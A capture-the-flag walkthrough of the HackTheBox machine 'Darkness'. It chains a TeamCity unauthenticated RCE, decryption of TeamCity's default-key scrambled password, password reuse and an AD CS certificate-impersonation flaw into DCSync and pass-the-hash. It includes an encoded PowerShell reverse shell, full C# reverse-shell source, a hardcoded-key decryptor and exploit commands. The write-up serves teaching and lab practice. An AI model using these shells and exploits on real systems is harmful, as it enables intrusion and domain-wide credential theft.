---
layout: writeup-layout.njk
title: "HTB Machine: Darkness — Full Walkthrough"
icon: "/img/darkness/darkness.webp"
date: 2026-12-19
category: BOOT2ROOT
tags: ["writeups", "htb", "boot2root", "windows", "active-directory", "teamcity", "AD CS", "DCSync" ]
tldr: "Unauthenticated RCE on an exposed TeamCity instance leads to a decrypted VCS credential, password reuse into the domain, and an AD CS 'Certighost' DC-impersonation bug that ends in DCSync and full domain compromise."
description: "A full recon-to-root walkthrough of Darkness (HackTheBox, Windows/Easy): TeamCity unauth RCE (CVE-2026-63077), TeamCity VCS credential decryption, password reuse, and AD CS DC impersonation via Certighost (CVE-2026-54121) to DCSync the Administrator hash."
---

| Field | Detail |
|---|---|
| **Author** | r3yshellz |
| **Platform / Difficulty** | HackTheBox Machine — Easy (585 xp) — Windows |
| **Machine Author** | TheCyberGeek |
| **Core Techniques** | Vhost/subdomain enumeration · Unauthenticated RCE (CVE-2026-63077) · TeamCity credential decryption · Password reuse · AD CS abuse / PKINIT (CVE-2026-54121, "Certighost") · DCSync · Pass-the-Hash |

### Attack Chain Overview

```mermaid
graph LR
A[Nmap recon] --> B[AD DS + IIS found]
B --> C[Subdomain fuzzing]
C --> D[devops-portal: TeamCity 2026.1.2]
D --> E["CVE-2026-63077: unauth RCE"]
E --> F[Foothold as svc_teamcity]
F --> G[TeamCity VCS creds: 3DES scramble]
G --> H[Password reuse -> l.dustiness]
H --> I[user.txt]
I --> J[Certipy: Machine template + EDITF flag]
J --> K["CVE-2026-54121 Certighost"]
K --> L[DC01$ certificate -> PKINIT hash]
L --> M[DCSync Administrator]
M --> N[Pass-the-Hash]
N --> O[root.txt]
```

### <svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 6h16M4 12h12M4 18h16"/></svg> Simple Explanation

Picture a company whose public website looks harmless, but one of its internal tools — a build server — is sitting on the internet with its front door unlocked. Walking through that door gets you a low-level service account, and in that account's paperwork you find a "locked" drawer holding a password that turns out to be secured with a lock anyone can pick. That password happens to work for a real employee login too (password reuse), which gets you further in. From there, a misconfigured "ID card printer" (the certificate authority) can be tricked into issuing an ID badge that claims to belong to the Domain Controller itself — and whoever holds that badge can ask the system for everyone else's passwords. That's the whole story of this box: one exposed tool, one reused password, and one certificate authority that trusted the wrong input.

---

## 1. Challenge Description

**Machine Information**

Darkness is an Easy-rated Windows Active Directory machine on HackTheBox. No challenge files or credentials were handed out — this was a black-box assessment starting from nothing but the target IP, typical of a real-world external pentest against a small AD environment.

> Note: the target's IP changed between testing sessions due to HackTheBox resetting the instance (`10.129.67.151` → `10.129.9.41` / `10.129.9.103`). All of them refer to the same machine, `DC01.DARKNESS.HTB`.

**Initial access info:**

| Component | Detail |
|---|---|
| Target | `DC01.DARKNESS.HTB` (Darkness, HTB — IP reused across sessions as `10.129.67.151` / `10.129.9.41` / `10.129.9.103`) |
| Initial Information | None — pure black-box recon, no credentials or hints provided |
| Note | No challenge files were provided; everything below was discovered through enumeration |

## 2. Concepts You Need to Understand

- **Active Directory Domain Services (AD DS):** Microsoft's system for managing users, computers, and permissions across a network from one central "phone book." Think of it as the HR database and security office of a company, rolled into one — it's why ports like 389 (LDAP) and 88 (Kerberos) show up on almost every Windows domain box.
- **Unauthenticated RCE via deserialization (CWE-502):** This happens when a service accepts data from the network and rebuilds it into a live object without checking whether that data is safe. It's like a factory that accepts "build instructions" from strangers and blindly assembles whatever is inside the box — including a bomb.
- **TeamCity "scrambled" secrets:** TeamCity (a CI/CD build server) stores passwords used for things like Git access in a "scrambled" format by default — not real encryption, just a reversible 3DES cipher with a fixed, publicly known key unless an administrator sets a custom one. Anyone who can read the config files can read the passwords.
- **AD CS & certificate-based impersonation:** Active Directory Certificate Services (AD CS) is Microsoft's internal "ID card office," issuing certificates that prove who a user or computer is. If the CA can be tricked into trusting unverified data about who's asking, it can hand out an ID badge for someone else — in this case, for the Domain Controller itself.
- **DCSync:** A technique that abuses the same replication permissions Domain Controllers use to sync password data with each other. If you can make the domain think you *are* a Domain Controller, you can ask for anyone's password hash, no exploit required — it's a built-in feature being used exactly as designed, just by the wrong "DC."
- **Pass-the-Hash:** Windows authentication can accept a password's hash directly instead of the plaintext password. If you have the hash, you don't need to crack it — you can log in with it as-is.

## 3. Reconstructing the Thought Process (Recon & Analysis)

**What I saw first:** A single target IP with no other context.
**Initial hypothesis:** Given it's an HTB "Boot2Root" box, there's almost certainly a web service and/or Active Directory services to enumerate — standard recon-first approach.
**Why that made sense:** HTB Windows/AD machines nearly always expose port 80/443 plus the AD DS port cluster (53, 88, 135, 389, 445...), so a full port sweep followed by service/version detection was the obvious first move.

#### Step 1 — Network Reconnaissance

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Map out the target's network footprint.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

```bash
$ sudo nmap -sS -p- -T4 --min-rate 1000 <TARGET-IP>
```
- Full 1–65535 TCP port sweep, fast scan first to get the complete port list.

```bash
$ sudo ntpdate <TARGET-IP>
```
- Kerberos is strict about clock skew, so syncing local time to the DC up front avoids authentication headaches later when attacking AD services.

```bash
$ nmap -sCV <TARGET-IP>
```
- Default scripts + version detection against the ports found above, to identify exactly what's running.

```bash
echo '<TARGET-IP> darkness.htb dc01.darkness.htb DC01' | sudo tee -a /etc/hosts
```
- Added the domain's hostnames to `/etc/hosts` so tools that care about SNI/Host headers (and Kerberos, which is picky about names) resolve correctly.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
Nmap scan report for darkness.htb (10.129.9.41)
Host is up (0.23s latency).
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Darkness Security
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-18 14:10:04Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB)
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-18 14:09 +0000
Nmap scan report for darkness.htb (10.129.9.41)
Host is up (0.23s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Darkness Security
| http-methods: 
|_  Potentially risky methods: TRACE
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-18 14:10:04Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.DARKNESS.HTB, DNS:DARKNESS.HTB, DNS:DARKNESS
| Not valid before: 2026-11-26T02:45:45
|_Not valid after:  2106-11-26T02:45:45
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.DARKNESS.HTB, DNS:DARKNESS.HTB, DNS:DARKNESS
| Not valid before: 2026-11-26T02:45:45
|_Not valid after:  2106-11-26T02:45:45
|_ssl-date: TLS randomness does not represent time
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.DARKNESS.HTB, DNS:DARKNESS.HTB, DNS:DARKNESS
| Not valid before: 2026-11-26T02:45:45
|_Not valid after:  2106-11-26T02:45:45
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.DARKNESS.HTB, DNS:DARKNESS.HTB, DNS:DARKNESS
| Not valid before: 2026-11-26T02:45:45
|_Not valid after:  2106-11-26T02:45:45
|_ssl-date: TLS randomness does not represent time
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-18T14:10:51
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_clock-skew: -1s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 105.59 seconds  
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
Full AD DS stack confirmed: Kerberos (88), LDAP (389/3268/636/3269), and a Domain Controller named `DC01.DARKNESS.HTB`. Alongside that, port 80 is running IIS with a web app ("Darkness Security") — that's the most promising entry point, so recon turns there next.

> **Insight:** On AD boxes, always sync your clock with `ntpdate`/`sudo timedatectl` before anything Kerberos-related — a skewed clock silently breaks ticket requests and wastes time debugging the wrong problem.

#### Step 2 — Website & Subdomain Enumeration

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find anything hidden behind the public-facing website.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> Checked the website interface first
![Darkness Security homepage](/img/darkness/step1.webp)
![Darkness Security homepage, footer detail](/img/darkness/step2.webp)
![Darkness Security homepage, team section](/img/darkness/step3.webp)
- A static marketing site. Two things stood out: a team member listed as **Lauren Dustiness**, Founder & CEO, and a contact address `sales@darkness.htb` in the footer. Nothing else looked dynamic, so the next move was directory and subdomain enumeration.

```bash
feroxbuster -u http://darkness.htb/ \
  -x asp,aspx,ashx,asmx,config,txt,html,zip,bak,old \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt
```
- Directory + file brute-force with common web extensions.

```bash
$ ffuf -u http://darkness.htb/ \
  -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -H "Host: FUZZ.darkness.htb" -mc all -ac
```
- Standard subdomain fuzzing against the vhost.

> **Failed Path:** Directory brute-forcing (`common.txt`, then the larger `raft-medium-words`) returned nothing but the static site itself. Subdomain fuzzing with the standard 5,000/20,000/110,000-word lists also came back empty. A detour into enumerating other AD services (Kerberos/LDAP/SMB) directly turned into a dead-end rabbit hole with nothing new. **Lesson:** generic wordlists are tuned for generic targets — once they're exhausted, it's time to *think like the organization* instead of brute-forcing harder.

**The pivot:** the marketing copy described "Darkness" as a security/defense company, which implied internal DevOps tooling (CI/CD, build servers) to manage their own products and the AD CS setup already spotted in the port scan. Modern infrastructure usually means modern DevOps tools too (TeamCity/Jenkins/GitLab, not legacy TFS), and those often sit on hyphenated subdomains (`devops-portal`, `ci-server`, etc.) that generic wordlists don't prioritize.

```bash
$ for h in devops-portal devopsportal darkness-devops teamcity-darkness youtrack hub upsource space jetbrains buildserver ci-server; do
  printf "%-20s " "$h"
  curl -s -o /dev/null -w "%{http_code} %{size_download}\n" -H "Host: $h.darkness.htb" http://10.129.9.41/
done
```
- A short, hand-picked list of common DevOps/CI subdomain names, based on that hypothesis.

```bash
$ ffuf -u http://darkness.htb/ \
  -w /usr/share/wordlists/seclists/Discovery/DNS/n0kovo_subdomains.txt \
  -H "Host: FUZZ.darkness.htb" -mc all -ac
```
- Confirmed the hypothesis with a wordlist specifically curated for hyphenated/compound subdomain names.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
devops-portal           [Status: 401, Size: 67, Words: 8, Lines: 2, Duration: 2245ms]
```

```bash
echo '<TARGET-IP> devops-portal' | sudo tee -a /etc/hosts
```

![devops-portal login page](/img/darkness/step4.webp)
- The subdomain resolved straight to a **TeamCity** login page — specifically **TeamCity 2026.1.2 (build 222647)**.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
Generic wordlists had been exhausted with nothing to show for it; switching to a hypothesis-driven, organization-specific guess (DevOps/CI naming) uncovered `devops-portal` — a TeamCity build server. That version immediately looked worth checking against known CVEs.

> **Insight:** When standard wordlists dry up, read the target's own marketing/about pages for clues about what kind of infrastructure the organization *likely* runs — then build a small, targeted wordlist around that instead of scaling up to ever-bigger generic ones.

## 4. Exploitation Process

#### Step 3 — Exploiting CVE-2026-63077 (TeamCity Unauthenticated RCE)

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Get a foothold by exploiting the exposed TeamCity instance.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

TeamCity 2026.1.2 is affected by **CVE-2026-63077**: a critical (CVSS 9.8) unauthenticated RCE in TeamCity On-Premises, caused by unsafe deserialization (CWE-502) in the build-agent polling protocol, fixed in 2025.11.7 / 2026.1.3. An attacker with HTTP(S) access can bypass authentication entirely and run commands with the privileges of the TeamCity server process.

> In short: the build-agent "check-in" endpoint accepts a message pretending to come from a trusted build agent. Because of a flaw in how TeamCity unpacks that message, a malicious payload slips past validation and gets executed on the server.

```bash
$ curl -sSI http://devops-portal.darkness.htb/app/agents/v1/
$ curl -sSI http://devops-portal.darkness.htb/app/agents/v1/ping
$ curl -sSI http://devops-portal.darkness.htb/app/agents/v1/checkVersion
```
- Confirmed the vulnerable agent-polling endpoints were reachable pre-auth.

Using the public PoC ([sfewer-r7/CVE-2026-63077](https://github.com/sfewer-r7/CVE-2026-63077)) to trigger blind RCE, then chaining to a reverse shell since the PoC doesn't return command output directly:

```bash
$ python3 -c "
import base64
payload = '\$client = New-Object System.Net.Sockets.TCPClient(\"10.10.14.89\",4444); ...'
print(base64.b64encode(payload.encode('utf-16-le')).decode())
"
```
- Base64/UTF-16LE-encoded PowerShell reverse shell, built for delivery via `-EncodedCommand`.

```bash
nc -lvnp 4444
```
- Listener up.

The first shell that came back was a typical unstable PowerShell reverse shell (no job control, breaks on interactive commands). To stabilize it, I compiled a small C# TCP relay that wraps `cmd.exe` with its stdin/stdout/stderr redirected across separate threads:

```csharp
using System;
using System.Diagnostics;
using System.IO;
using System.Net.Sockets;
using System.Threading;
class S {
  static TcpClient c; static NetworkStream s; static Process p;
  static void Main(string[] a) {
    c = new TcpClient(a[0], int.Parse(a[1]));
    c.NoDelay = true;
    s = c.GetStream();
    var psi = new ProcessStartInfo("cmd.exe") {
      UseShellExecute = false, RedirectStandardInput = true,
      RedirectStandardOutput = true, RedirectStandardError = true, CreateNoWindow = true
    };
    p = Process.Start(psi);
    new Thread(PumpIn).Start(); new Thread(() => Pump(p.StandardOutput.BaseStream)).Start();
    new Thread(() => Pump(p.StandardError.BaseStream)).Start();
    p.WaitForExit();
  }
  static void PumpIn() {
    byte[] b = new byte[4096]; int n;
    while ((n = s.Read(b, 0, b.Length)) > 0) { p.StandardInput.BaseStream.Write(b, 0, n); p.StandardInput.BaseStream.Flush(); }
  }
  static void Pump(Stream st) {
    byte[] b = new byte[4096]; int n;
    while ((n = st.Read(b, 0, b.Length)) > 0) { s.Write(b, 0, n); s.Flush(); }
  }
}
```
- Served it with `python3 -m http.server 8000`, then used a small PowerShell one-liner (downloaded via the unstable shell) to fetch it, compile it with `csc.exe`, and launch it — giving a clean, interactive shell.

```bash
python3 gen_shell.py        # builds the download + compile + execute one-liner
rlwrap nc -lvnp 4444         # catch the stable shell
bash run.sh                  # trigger it via the exploit
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
$ python3 CVE-2026-63077.py --cmd "powershell -e <base64...>" http://devops-portal.darkness.htb
=======================================================================================
Rapid7 Labs - JetBrains TeamCity unauthenticated RCE via agent polling (CVE-2026-63077)
=======================================================================================
[+] Targeting: http://devops-portal.darkness.htb
[+] Registering session: /app/agents/v1/register returned session 1:0172d764aab95784a46ce9ceda38eccd
[+] Triggering deserialization: /app/agents/v1/commands/error returned HTTP 500
[+] Triggering JSPWS payload: /b71f0a293436.jspws returned HTTP 200
[+] Command executed: powershell -e <base64...>
```

```text
$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.14.89] from (UNKNOWN) [10.129.9.41] 57371
whoami
darkness\svc_teamcity
PS C:\TeamCity\bin> hostname
DC01
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
CVE-2026-63077 confirmed and exploited cleanly with the public PoC, landing a shell as `darkness\svc_teamcity` — the domain service account running TeamCity itself. The first reverse shell was unstable enough to need the C#-relay upgrade before anything productive could be done with it.

#### Step 4 — Post-Exploitation TeamCity Enumeration

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find anything in the TeamCity configuration that enables escalation.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

```bat
:: --- Who are the targets & available lateral paths ---
whoami /fqdn
net user l.dustiness /domain
net group "Domain Admins" /domain

:: --- TeamCity config & VCS roots (credential sources) ---
dir C:\ProgramData\JetBrains\TeamCity\config
type C:\ProgramData\JetBrains\TeamCity\config\database.properties
dir /s /b C:\ProgramData\JetBrains\TeamCity\config\projects
findstr /S /I "zxx" C:\ProgramData\JetBrains\TeamCity\config\projects\*
```
- TeamCity stores external-system credentials (VCS roots, etc.) inside its project config XML. By default those values are only *scrambled*, not properly encrypted, and are flagged in the XML with a `zxx` prefix — unless an admin has configured a custom encryption key (confirmed absent here, since there was no `encryption-config.xml`).

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
C:\ProgramData\JetBrains\TeamCity\config\projects\PlatformEngineering\vcsRoots\PlatformEngineering_InfraScripts.xml:
  <param name="secure:password" value="<redacted>" />
```
- A VCS Root credential, scrambled with TeamCity's default fixed-key 3DES-ECB scheme.

```bash
python3 -c 'from Crypto.Cipher import DES3; from binascii import unhexlify
key=bytes(b & 0xff for b in [61,22,11,57,110,89,-20,-1,0,99,111,-120,55,4,-9,10,11,45,71,-89,21,-99,54,51])
unscramble = lambda v: (p := DES3.new(key, DES3.MODE_ECB).decrypt(unhexlify(v.lstrip("zxx"))))[:-p[-1]].decode()
print(unscramble("<encrypted value>"))'
```
- TeamCity's default "scrambling" key is publicly documented and reversible, so anyone with read access to the config files — which `svc_teamcity` has by design — can recover the plaintext password.

```bash
$ nxc winrm 10.129.9.103 -u l.dustiness -p '<REDACTED>'
```

```text
WINRM       10.129.9.103    5985   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DARKNESS.HTB)
WINRM       10.129.9.103    5985   DC01             [+] DARKNESS.HTB\l.dustiness:<REDACTED> (Pwn3d!)
```
- The decrypted VCS password was reused by the real domain user `l.dustiness` (the "Lauren Dustiness" spotted on the website earlier) for their WinRM login too.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
Reading TeamCity's own config gave up a "scrambled" (not encrypted) VCS password, and that password turned out to be reused by a real domain account — `l.dustiness` — for WinRM access. One misconfiguration (default scrambling key) plus one bad habit (password reuse) equals a path straight into the domain.

> **Caution:** The password recovered in this step has been redacted in this writeup. If you're reproducing this on your own lab, never publish real credentials — even lab ones — verbatim.

#### Step 5 — Lateral Movement & AD CS Enumeration

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find a path from `l.dustiness` to Administrator.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

```bash
$ evil-winrm -i 10.129.9.103 -u l.dustiness -p '<REDACTED>'
```

```text
*Evil-WinRM* PS C:\Users\l.dustiness\Desktop> type user.txt
<redacted>
```
- First flag down. Next step: find a privesc path.

```bash
$ bloodhound-python -u l.dustiness -p '<REDACTED>' -d darkness.htb -dc DC01.darkness.htb -ns 10.129.9.103 -c All
```
- Collected the AD graph to look for ACL-based privesc paths.

![BloodHound AD Relation](/img/darkness/step5.webp)

> **Failed Path:** BloodHound showed no outbound ACL edges from `l.dustiness` toward Administrator or Domain Admins — no classic ACL abuse chain available. **Lesson:** a clean BloodHound graph doesn't mean there's no privesc path; it just means it isn't an *ACL* path. AD CS deserves its own dedicated look.

```bash
$ certipy find -u l.dustiness@darkness.htb -p '<REDACTED>' -dc-ip 10.129.9.103 -vulnerable -enabled -stdout
```
- AD CS surface enumeration: checking for classic ESCx template misconfigurations.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
Certificate Authorities: DARKNESS-CA
  Web Enrollment: HTTP Disabled, HTTPS Disabled
  User Specified SAN: Disabled
  Access Rights: Enroll — DARKNESS.HTB\Authenticated Users
Certificate Templates: Machine (Display Name: Computer)
  Enabled: True, Client Authentication: True
  Enrollee Supplies Subject: False
  Certificate Name Flag: SubjectAltRequireDns, SubjectRequireDnsAsCn
  Enrollment Rights: Domain Admins, Domain Computers, Enterprise Admins
```
- No obvious ESC1/ESC2/ESC3/ESC6/ESC7/ESC8 (web enrollment is down, no SAN override, no ManageCA rights). But the `Machine` template requires the CA to look up the requester's DNS identity from AD rather than letting the requester specify it — and separately, the CA had `EDITF_ENABLECHASECLIENTDC` (flag value `0x100000`) enabled, meaning it would follow a client-supplied "chase DC" (CDC) hint when resolving that identity.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
With no ACL path and no classic ESCx template flaw, the `EDITF_ENABLECHASECLIENTDC` flag stood out as the real lead — it's exactly the condition exploited by **CVE-2026-54121 ("Certighost")**.

#### Step 6 — Privilege Escalation via CVE-2026-54121 ("Certighost")

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Escalate to Administrator using the AD CS misconfiguration found above.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

**CVE-2026-54121 ("Certighost")**, discovered by Aniq Fakhrul (@aniqfakhrul) and Muhammad Ali (@h0j3n), is a CVSS 8.8 improper-authorization flaw (CWE-285) in AD CS, patched by Microsoft on July 14, 2026. It lets any authenticated low-privileged domain user manipulate attributes on a machine account they control (enabled by the default `ms-DS-MachineAccountQuota`) to request a certificate that impersonates a Domain Controller.

> In plain terms: the CA needed to verify "who is really asking for this certificate," and it was willing to ask a remote server the attacker controls for the answer — then believe whatever that server said. The attacker stands up a fake SMB/LDAP server, tells the CA "this request is definitely from DC01," and the CA issues a Domain Controller certificate on the spot.

```bash
$ sudo nc -lvnp 445
$ sudo nc -lvnp 389
```
```powershell
Test-NetConnection 10.10.14.89 -Port 445
Test-NetConnection 10.10.14.89 -Port 389
```
- Confirmed the attacker box could receive inbound connections from the DC on the ports the rogue SMB/LDAP servers would need.

```bash
$ git clone https://github.com/aniqfakhrul/CVE-2026-54121 && cd CVE-2026-54121
```
- Public PoC for Certighost, named `certighost.py`.

```bash
$ sudo python3 certighost.py \
  -d darkness.htb -u l.dustiness -p '<REDACTED>' \
  --dc-ip 10.129.9.103 --ca DARKNESS-CA --ca-ip 10.129.9.103 \
  --listener 10.10.14.89 --target-san 'DC01$' --template Machine --debug
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
[*] Creating computer: GHOSTDTGXSFQZ$
[*] Starting rogue servers (LSA:445 + LDAP:389)
[*] Requesting certificate (template=Machine, cdc=10.10.14.89)
[DEBUG] Rogue SMB NetLogon: validating DARKNESS\DC01$ — NTSTATUS 0x00000000 (STATUS_SUCCESS)
[DEBUG] CA RPC: request_id=11, disposition=3 (CR_DISP_ISSUED)
    Saved: dc01.pfx
[*] PKINIT as DC01$
[*] Got hash for DC01$:
    DC01$:aad3b435b51404eeaad3b435b51404ee:<NT_DC01>
    ccache: dc01.ccache
[*] GGWP
```
- The CA issued a valid certificate for `DC01$` to a rogue computer account (`GHOSTDTGXSFQZ$`), proving the requester's real identity never mattered once the CA trusted the forged DNS lookup. PKINIT authentication with that certificate yielded the DC's own NT hash.

```bash
$ secretsdump.py -hashes :<NT_DC01> 'darkness.htb/DC01$@10.129.9.103' -just-dc-user Administrator
```
- `DC01$` has `DS-Replication-Get-Changes-All` rights by default (every DC does), so its hash is enough to DCSync any account — including Administrator.

```text
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
Administrator:500:<redacted>:<redacted>:::
```

```bash
$ evil-winrm -i 10.129.9.103 -u Administrator -H <NT_ADMIN>
```
- Pass-the-Hash straight into an Administrator shell — no cracking needed.

```text
*Evil-WinRM* PS C:\Users\Administrator> whoami
darkness\administrator
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
<redacted>
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
By exploiting Certighost's trust in a forged DNS "chase" lookup, a low-privileged domain account was turned into a valid Domain Controller certificate, which converted directly into the Domain Controller's own NT hash. From there, DCSync and Pass-the-Hash are textbook moves: one abuses a legitimate AD replication feature, the other skips password cracking entirely. Box owned.

### Exploit / Solver Script (full chain summary)

```text
1. Enumerate services (nmap), identify AD DS + IIS, add vhosts to /etc/hosts.
2. Exhaust generic wordlists on darkness.htb, pivot to a DevOps/CI-themed
   subdomain guess, and find devops-portal -> TeamCity 2026.1.2.
3. Exploit CVE-2026-63077 (TeamCity unauth RCE) for a foothold as svc_teamcity,
   then stabilize the shell.
4. Read TeamCity's config files, recover and decrypt the scrambled VCS Root
   password (default 3DES key), and reuse it to log in as l.dustiness (user.txt).
5. Run BloodHound (no ACL path found) and Certipy (finds the Machine template +
   EDITF_ENABLECHASECLIENTDC flag on DARKNESS-CA).
6. Exploit CVE-2026-54121 ("Certighost") to get a DC01$ certificate, PKINIT to
   its NT hash, DCSync the Administrator hash, and Pass-the-Hash in (root.txt).
```

## 5. Failed Attempts & Lessons Learned

| Attempt | Why it failed | Lesson |
|---|---|---|
| Directory brute-force on `darkness.htb` with `common.txt` and `raft-medium-words` | The site is a static marketing page — nothing dynamic to find | Confirm whether the target is even likely to have hidden endpoints before escalating wordlist size |
